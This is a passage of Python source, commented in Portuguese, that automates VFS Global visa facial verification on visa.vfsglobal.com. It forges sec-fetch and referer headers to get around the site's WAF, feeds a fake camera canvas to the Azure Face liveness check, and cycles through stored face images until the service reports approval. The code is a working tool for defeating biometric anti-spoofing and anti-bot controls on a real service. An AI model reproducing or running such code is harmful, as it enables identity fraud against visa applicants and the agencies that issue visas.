                # ── liveness na PÁGINA REAL da VFS (ou, fallback, clone local) ──
                httpd = None
                if real_page:
                    destino = iv_url                     # origem = visa.vfsglobal.com
                else:
                    httpd, porta = _servidor_local(sdk_dir)
                    destino = f"http://127.0.0.1:{porta}/index.html"
                # A app da VFS só serve /iframe/index.html como IFRAME da própria página
                # (sec-fetch-dest=iframe, same-origin, com referer). Uma navegação directa
                # vem com sec-fetch=document/none e é recusada (403201). Reescrevemos os
                # cabeçalhos do pedido para serem IGUAIS aos do carregamento real.
                if real_page:
                    _ref = (f"https://visa.vfsglobal.com/{cfg.get('countrycode','ago')}/en/"
                            f"{cfg.get('missioncode','prt')}/fv-liveness")
                    async def _hdr_iframe(route):
                        try:
                            rq = route.request
                            if "iframe/index.html" in rq.url:
                                h = dict(rq.headers)
                                h["referer"] = _ref
                                h["sec-fetch-dest"] = "iframe"
                                h["sec-fetch-mode"] = "navigate"
                                h["sec-fetch-site"] = "same-origin"
                                h["sec-fetch-user"] = "?1"
                                await route.continue_(headers=h)
                            else:
                                await route.continue_()
                        except Exception:
                            try: await route.continue_()
                            except Exception: pass
                    try:
                        await pg.route("**/iframe/index.html", _hdr_iframe)
                    except Exception:
                        pass
                try:
                    await pg.add_init_script(_DRIVER_JS.replace("%TOKEN%", json.dumps(_token_sessao(auth_token))))
                    # ── WARM-UP: ligar a sessão do browser à sessão da app ANTES do iframe ──
                    # Se formos DIRECTAMENTE a /iframe/index.html, o WAF da VFS dá 403201
                    # (não há referer real, não há sec-fetch=same-origin verdadeiro, não há
                    # histórico de navegação no SPA, não há sessionStorage da aplicação).
                    # O fluxo REAL do utilizador passa sempre pela página de login primeiro
                    # (SPA carrega → valida sessão → só depois rende o iframe). Replicamos
                    # isso: um goto à página de login AQUI, com cookies+UA da sessão API,
                    # deixa o browser com o mesmo "estado" do fluxo real. Depois o goto ao
                    # iframe parte dessa origem → o browser envia referer=/login e
                    # sec-fetch=same-origin AUTOMATICAMENTE (não fingidos por route()).
                    if real_page:
                        _login_url = (f"https://visa.vfsglobal.com/{cfg.get('countrycode','ago')}/en/"
                                      f"{cfg.get('missioncode','prt')}/login")
                        try:
                            if debug:
                                log(f"   [azure] WARM-UP: a abrir {_login_url} (para a sessão do browser ligar à da app)")
                            r_warm = await pg.goto(_login_url, wait_until="domcontentloaded", timeout=45000)
                            if debug:
                                _st = r_warm.status if r_warm else "?"
                                _t = (await pg.inner_text("body"))[:140].strip()
                                log(f"   [azure] WARM-UP status={_st} corpo='{_t}'")
                            # pequeno respiro p/ o SPA inicializar (CF Turnstile pode disparar aqui)
                            await asyncio.sleep(1.5)
                            # screenshot do warm-up (ver se chegámos à página real ou a erro CF)
                            try:
                                await pg.screenshot(path=os.path.join(
                                    os.path.dirname(face_path),
                                    "_debug_facial", "warmup_login.png"))
                            except Exception:
                                pass
                        except Exception as e:
                            if debug:
                                log(f"   [azure] WARM-UP falhou: {e} (continuo na mesma)")
                    if debug:
                        log(f"   [azure] liveness em: {destino}")
                    await pg.goto(destino, wait_until="load", timeout=45000)
                    # screenshot IMEDIATAMENTE após goto ao iframe — se foi 403201, vê-se
                    try:
                        await pg.screenshot(path=os.path.join(
                            os.path.dirname(face_path),
                            "_debug_facial", "iframe_inicial.png"))
                        _corpo_ini = (await pg.inner_text("body"))[:200].strip()
                        if debug and _corpo_ini:
                            log(f"   [azure] iframe-inicial corpo='{_corpo_ini[:200]}'")
                    except Exception:
                        pass
                    # ── espera com SCREENSHOTS periódicos (p/ VER o que o SDK renderiza) ──
                    shot_dir = os.path.join(os.path.dirname(face_path), "_debug_facial")
                    try:
                        os.makedirs(shot_dir, exist_ok=True)
                    except Exception:
                        pass
                    deadline = asyncio.get_event_loop().time() + int(fcfg.get("timeout_ms", 75000)) / 1000.0
                    tiro, verdict, ciclo = 0, None, 0
                    while asyncio.get_event_loop().time() < deadline:
                        try:
                            verdict = await pg.evaluate("window.__fim")
                        except Exception:
                            verdict = None
                        if verdict is not None:
                            # NÃO sair já: continuar a filmar o que a página faz DEPOIS da
                            # verificação ("Done, finishing up…" e o que vier a seguir).
                            log(f"   [azure] veredicto do SDK: {json.dumps(verdict, ensure_ascii=False)[:400]}")
                            for _k in range(10):  # ~5s extra de screenshots pós-verificação
                                try:
                                    tiro += 1
                                    await pg.screenshot(path=os.path.join(shot_dir, f"pos_{_k:02d}.png"))
                                except Exception:
                                    pass
                                try:
                                    corpo_pos = (await pg.inner_text("body"))[:120]
                                    if corpo_pos.strip():
                                        log(f"   [pos-verif] ecrã: {corpo_pos.strip()[:120]}")
                                except Exception:
                                    pass
                                await asyncio.sleep(0.5)
                            break
                        # clicar os botões de avanço do SDK (Playwright atravessa shadow DOM)
                        try:
                            await _clicar_avancar(pg, log, debug)
                        except Exception:
                            pass
                        # screenshot a CADA ciclo (~0.5s) p/ apanhar a sequência de flash
                        # e o momento exacto do erro. Cap em 240 p/ não encher o disco.
                        if debug and tiro < 240:
                            try:
                                tiro += 1
                                p = os.path.join(shot_dir, f"liveness_{tiro:03d}.png")
                                await pg.screenshot(path=p)
                                # + o CANVAS da câmara falsa = exactamente o que a Azure recebe
                                try:
                                    durl = await pg.evaluate(
                                        "(function(){try{var c=window.__fcCanvas||(window.top&&window.top.__fcCanvas);"
                                        "return c?c.toDataURL('image/jpeg',0.75):null;}catch(_){return null;}})()"
                                    )
                                    if durl and "," in durl:
                                        import base64 as _b64
                                        with open(os.path.join(shot_dir, f"cam_{tiro:03d}.jpg"), "wb") as _f:
                                            _f.write(_b64.b64decode(durl.split(",", 1)[1]))
                                except Exception:
                                    pass
                                if tiro % 6 == 0:
                                    log(f"   [azure] 📸 {tiro} shots (ecrã + câmara) -> {shot_dir}")
                            except Exception:
                                pass
                        ciclo += 1
                        await asyncio.sleep(0.5)
                    if verdict is not None:
                        return verdict
                    corpo = ""
                    try:
                        corpo = (await pg.inner_text("body"))[:160]
                    except Exception:
                        pass
                    return {"ok": False, "erro": "timeout do liveness" + (f" · ecrã: {corpo}" if corpo else "")}
                finally:
                    if httpd is not None:
                        try:
                            httpd.shutdown()
                        except Exception:
                            pass
            if sdk_url:
                # fallback antigo: importar o SDK de um URL único (azure-ai-vision-face-ui)
                await pg.set_content(_pagina_liveness(sdk_url))
                await pg.wait_for_function("window.__run !== undefined", timeout=15000)
                await pg.evaluate("t => window.__run(t)", auth_token)
                try:
                    await pg.wait_for_function("window.__fim !== null", timeout=60000)
                    return await pg.evaluate("window.__fim") or {"ok": False, "erro": "sem veredicto"}
                except Exception:
                    return {"ok": False, "erro": "timeout do liveness (SDK)"}
            # ── QUICK LINK: a Azure aloja a liveness; nós só alimentamos a câmara ──
            import urllib.parse
            base = fcfg.get("quickLink") or QUICK_LINK_DEFAULT
            sep = "&" if "?" in base else "?"
            url = f"{base}{sep}s={urllib.parse.quote(auth_token, safe='')}"
            await pg.goto(url, wait_until="domcontentloaded", timeout=30000)
            # auto-clicar num botão de início/consentimento, se existir
            for txt in ("Start", "Começar", "Iniciar", "Continue", "Continuar", "Agree", "Aceitar", "I agree"):
                try:
                    b = pg.get_by_role("button", name=re.compile(txt, re.I))
                    if await b.count() > 0:
                        await b.first.click(timeout=2500)
                        if debug: log(f"   [azure] cliquei '{txt}'")
                        break
                except Exception:
                    pass
            # deixar a liveness correr (passiva+ativa). A Azure processa a câmara falsa.
            # O veredicto REAL vem do idnfystatus da VFS (o verificar() faz o polling).
            await pg.wait_for_timeout(int(fcfg.get("espera_ms", 22000)))
            txt_pg = ""
            try:
                txt_pg = (await pg.inner_text("body"))[:200]
            except Exception:
                pass
            if re.search(r"spoof|not live|fail|erro|error|unable", txt_pg, re.I):
                return {"ok": False, "erro": "página Azure indicou falha: " + txt_pg[:120]}
            return {"ok": True, "nota": "liveness correu (confirmar no idnfystatus)"}
        except Exception as e:
            return {"ok": False, "erro": f"navegação liveness: {e}"}
        finally:
            if _cdp:
                # NÃO fechar o teu Chrome nem o contexto existente — só a página que abrimos
                try:
                    await pg.close()
                except Exception:
                    pass
            else:
                try: await ctx.close()
                except Exception: pass
                try: await navegador.close()
                except Exception: pass


# ── orquestração do facial ──────────────────────────────────────────────────
def _idnfytoken(login_res, c, aurn):
    r = vfs.api_call(login_res, "POST", "/appointment/idnfytoken", P.p_idnfy_token(login_res["loginUser"], c, aurn))
    d = r.get("data") or {}
    if isinstance(d.get("error"), dict):
        e = d["error"]; desc = str(e.get("description") or e.get("code") or "")
        semretry = str(d.get("Retryleft")) == "0"
        if e.get("code") == 4923 or semretry or re.search(r"not possible to proceed with the facial", desc, re.I):
            return None, None, {"fatal": True, "erro": "limite de verificações faciais esgotado nesta conta (4923/Retryleft:0)"}
        if re.search(r"invalid\s*request", desc, re.I):
            return None, None, {"fatal": True, "erro": "idnfytoken Invalid Request (aurn já verificado/marcado)"}
        return None, None, {"fatal": False, "erro": "idnfytoken: " + desc}
    ref = d.get("requestRefNumber") or d.get("requestrefnumber")
    tok = d.get("redirectUrl") or d.get("redirecturl")
    if not ref or not tok:
        return None, None, {"fatal": False, "erro": "idnfytoken sem requestRefNumber/redirectUrl"}
    return ref, tok, None


def _idnfystatus(login_res, c, aurn, ref):
    r = vfs.api_call(login_res, "POST", "/appointment/idnfystatus", P.p_idnfy_status(login_res["loginUser"], c, aurn, ref))
    d = r.get("data") or {}
    # devolve também o dict completo p/ sabermos PORQUE nega (spoof vs verify/match)
    return str(d.get("status") or "").upper(), d.get("canAllowRetry"), (d if isinstance(d, dict) else {})


async def verificar(login_res, cfg, prep, job, log=print):
    """Facial de um cliente. Tenta as caras da pasta por ordem até APPROVED.
    Devolve {ok:True} ou {ok:False, erro, fatal}."""
    c = prep["c"]
    aurn = prep["aurn"]
    # ignorar ficheiros .y4m (são cache de câmara que NÓS geramos, não são "caras")
    faces = [f for f in (job.faces or []) if not f.lower().endswith(".y4m")]
    if not faces:
        return {"ok": False, "erro": "cliente sem cara (face.*) na pasta", "fatal": True}

    ultimo = "sem tentativa"
    for idx, face in enumerate(faces):
        ref, tok, err = await asyncio.to_thread(_idnfytoken, login_res, c, aurn)
        if err:
            if err["fatal"]:
                return {"ok": False, "erro": err["erro"], "fatal": True}
            ultimo = err["erro"]; await asyncio.sleep(2); continue

        log(f"   facial: sessão {str(ref)[:8]} · cara {os.path.basename(face)} (pool {_POOL_TAM})")
        async with _pool(cfg):
            liv = await _liveness_azure(tok, face, cfg, log, login_res)
        if liv.get("fatal"):
            return {"ok": False, "erro": liv["erro"], "fatal": True}
        if not liv.get("ok"):
            ultimo = liv.get("erro", "liveness falhou")
            log(f"   facial: Azure não passou ({ultimo}) — próxima cara se houver")
            continue

        # Azure passou -> esperar a VFS confirmar (idnfystatus).
        # LOG TOTAL: mostramos CADA leitura (nº, status e corpo) para ver se o estado
        # evolui ao voltar ao site (PENDING→DENIED/APPROVED) ou se já volta decidido.
        log("   facial: Azure OK — a aguardar aprovação da VFS… (a ler idnfystatus repetidamente)")
        t0 = asyncio.get_event_loop().time()
        _poll = 0
        _anterior = None
        while asyncio.get_event_loop().time() - t0 < 70:
            await asyncio.sleep(2.5)
            _poll += 1
            status, _retry, _full = await asyncio.to_thread(_idnfystatus, login_res, c, aurn, ref)
            try:
                corpo = json.dumps(_full, ensure_ascii=False)
            except Exception:
                corpo = str(_full)
            # mostra sempre o status; mostra o corpo inteiro quando muda (ou na 1ª vez)
            if corpo != _anterior:
                log(f"   [vfs-status #{_poll}] {corpo[:900]}")
                _anterior = corpo
            else:
                log(f"   [vfs-status #{_poll}] status={status} (igual)")
            if re.search(r"APPROV|SUCCESS|COMPLET|VERIFIED|ACCEPT|PASS", status) and not re.search(r"NOT|FAIL|DENY|REJECT|UNVERIF", status):
                log("   facial: ✅ APROVADO pela VFS")
                return {"ok": True}
            if re.search(r"DENIED|DENY|REJECT|FAIL", status):
                ultimo = f"VFS negou o rosto ({status})"
                # continua a ler mais umas vezes p/ ver se o estado ainda muda
                for _extra in range(4):
                    await asyncio.sleep(2.5)
                    _poll += 1
                    st2, _r2, f2 = await asyncio.to_thread(_idnfystatus, login_res, c, aurn, ref)
                    try:
                        c2 = json.dumps(f2, ensure_ascii=False)
                    except Exception:
                        c2 = str(f2)
                    log(f"   [vfs-status #{_poll} pós-DENIED] {c2[:600]}")
                    if re.search(r"APPROV|SUCCESS|VERIFIED|ACCEPT", st2) and not re.search(r"NOT|FAIL|DENY|REJECT", st2):
                        log("   facial: ✅ APROVADO pela VFS (mudou depois)")
                        return {"ok": True}
                break
        else:
            ultimo = "Azure passou mas a VFS não confirmou a tempo"
        log(f"   facial: {ultimo} — próxima cara se houver")

    # esgotou as caras
    return {"ok": False, "erro": ultimo, "fatal": (len(faces) <= 1)}
